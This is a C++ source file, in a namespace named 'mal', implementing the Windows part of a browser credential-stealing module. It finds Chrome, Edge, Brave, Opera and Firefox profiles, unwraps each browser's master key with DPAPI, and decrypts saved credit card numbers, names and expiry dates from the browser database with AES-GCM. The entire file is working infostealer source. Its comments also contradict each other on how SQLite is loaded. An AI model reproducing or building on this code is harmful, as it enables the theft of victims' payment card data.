// Windows build of the browser credential module:
//  - master key: DPAPI (CryptUnprotectData)
//  - card values: AES-256-GCM via BCrypt
//  - database access: sqlite3.dll loaded at runtime (no import dependency)
#include "browser.h"
#include "common.h"

#include <windows.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include "sqlite3.h"

#include <cstring>
#include <fstream>
#include <iterator>
#include <map>

#ifdef _MSC_VER
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "bcrypt.lib")
#endif

#ifndef NT_SUCCESS
#define NT_SUCCESS(x) ((x) >= 0)
#endif
#ifndef BCRYPT_AUTH_TAG_MUST_BE_VERIFIED
#define BCRYPT_AUTH_TAG_MUST_BE_VERIFIED 0x00000004
#endif

namespace mal {

const char* credit_cards_query() {
    return "SELECT guid, name_on_card, expiration_month, expiration_year, "
           "card_number_encrypted FROM credit_cards";
}

const char* brave_app_path_registry_key() {
    return "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\brave.exe";
}

std::vector<std::string> browser_profile_paths(const std::string& home) {
    return {
        home + "\\Google\\Chrome\\User Data",
        home + "\\Microsoft\\Edge\\User Data",
        home + "\\BraveSoftware\\Brave-Browser\\User Data",
        home + "\\Opera Software\\Opera Stable",
        home + "\\Mozilla\\Firefox\\Profiles",
    };
}

std::vector<uint8_t> dpapi_unprotect(const std::vector<uint8_t>& blob) {
    DATA_BLOB in{static_cast<DWORD>(blob.size()),
                 const_cast<BYTE*>(blob.data())};
    DATA_BLOB out{};
    if (!CryptUnprotectData(&in, nullptr, nullptr, nullptr, nullptr, 0, &out))
        return {};
    std::vector<uint8_t> result(out.pbData, out.pbData + out.cbData);
    LocalFree(out.pbData);
    return result;
}

std::vector<uint8_t> read_master_key(const std::string& local_state_path) {
    std::ifstream in(local_state_path, std::ios::binary);
    if (!in) return {};
    const std::string text((std::istreambuf_iterator<char>(in)),
                           std::istreambuf_iterator<char>());
    json state;
    try { state = json_parse(text); } catch (...) { return {}; }
    const std::string b64 = state["os_crypt"]["encrypted_key"].get<std::string>();
    if (b64.empty()) return {};
    auto blob = base64_decode(b64);
    static const char tag[] = "DPAPI";
    if (blob.size() >= 5 && std::memcmp(blob.data(), tag, 5) == 0)
        blob.erase(blob.begin(), blob.begin() + 5);
    return dpapi_unprotect(blob);
}

std::string decrypt_browser_value(const std::vector<uint8_t>& encrypted,
                                  const std::vector<uint8_t>& key) {
    if (key.size() != 32 || encrypted.size() < 32) return {};
    if (std::memcmp(encrypted.data(), "v10", 3) != 0 &&
        std::memcmp(encrypted.data(), "v20", 3) != 0) {
        const auto plain = dpapi_unprotect(encrypted);
        return std::string(plain.begin(), plain.end());
    }
    const size_t cipher_len = encrypted.size() - 3 - 12 - 16;
    const BYTE* nonce = encrypted.data() + 3;
    const BYTE* cipher = encrypted.data() + 15;
    const BYTE* tag = cipher + cipher_len;

    BCRYPT_ALG_HANDLE alg = nullptr;
    if (!NT_SUCCESS(BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, nullptr, 0)))
        return {};
    BCRYPT_KEY_HANDLE hkey = nullptr;
    struct KeyBlob {
        BCRYPT_KEY_DATA_BLOB_HEADER header;
        BYTE key[32];
    } blob{};
    blob.header.dwMagic = BCRYPT_KEY_DATA_BLOB_MAGIC;
    blob.header.dwVersion = BCRYPT_KEY_DATA_BLOB_VERSION1;
    blob.header.cbKeyData = 32;
    std::memcpy(blob.key, key.data(), 32);
    NTSTATUS status = BCryptImportKey(alg, nullptr, BCRYPT_KEY_DATA_BLOB, &hkey,
                                      nullptr, 0, reinterpret_cast<PUCHAR>(&blob),
                                      sizeof(blob), 0);
    if (!NT_SUCCESS(status)) { BCryptCloseAlgorithmProvider(alg, 0); return {}; }

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO auth{};
    BCRYPT_INIT_AUTH_MODE_INFO(auth);
    auth.pbNonce = const_cast<PUCHAR>(nonce);
    auth.cbNonce = 12;
    auth.pbTag = const_cast<PUCHAR>(tag);
    auth.cbTag = 16;
    auth.dwFlags = BCRYPT_AUTH_TAG_MUST_BE_VERIFIED;

    std::vector<BYTE> out(cipher_len + 16);
    DWORD result = 0;
    status = BCryptDecrypt(hkey, const_cast<PUCHAR>(cipher), static_cast<DWORD>(cipher_len),
                           &auth, nullptr, 0, out.data(), static_cast<DWORD>(out.size()),
                           &result, 0);
    std::string plain;
    if (NT_SUCCESS(status)) plain.assign(out.begin(), out.begin() + result);
    BCryptDestroyKey(hkey);
    BCryptCloseAlgorithmProvider(alg, 0);
    return plain;
}

// SQLite is the vendored amalgamation, linked into the binary like the original.
std::vector<CreditCard> read_credit_cards(const std::string& web_data_db,
                                          const std::vector<uint8_t>& master_key) {
    std::vector<CreditCard> cards;
    sqlite3* db = nullptr;
    if (sqlite3_open_v2(web_data_db.c_str(), &db, SQLITE_OPEN_READONLY, nullptr) != SQLITE_OK) {
        if (db) sqlite3_close(db);
        return cards;
    }
    sqlite3_stmt* stmt = nullptr;
    if (sqlite3_prepare_v2(db, credit_cards_query(), -1, &stmt, nullptr) != SQLITE_OK) {
        sqlite3_close(db);
        return cards;
    }
    while (sqlite3_step(stmt) == SQLITE_ROW) {
        CreditCard c;
        auto col = [&](int i) {
            const unsigned char* p = sqlite3_column_text(stmt, i);
            const int n = sqlite3_column_bytes(stmt, i);
            return p ? std::string(reinterpret_cast<const char*>(p), n) : std::string();
        };
        c.guid = col(0);
        c.name_on_card = col(1);
        c.expiration_month = col(2);
        c.expiration_year = col(3);
        const int n = sqlite3_column_bytes(stmt, 4);
        const void* blob = sqlite3_column_blob(stmt, 4);
        if (blob && n > 0) {
            const std::vector<uint8_t> enc(static_cast<const BYTE*>(blob),
                                           static_cast<const BYTE*>(blob) + n);
            const std::string number = decrypt_browser_value(enc, master_key);
            c.card_number_encrypted.assign(number.begin(), number.end());
        }
        cards.push_back(c);
    }
    sqlite3_finalize(stmt);
    sqlite3_close(db);
    return cards;
}

} // namespace mal
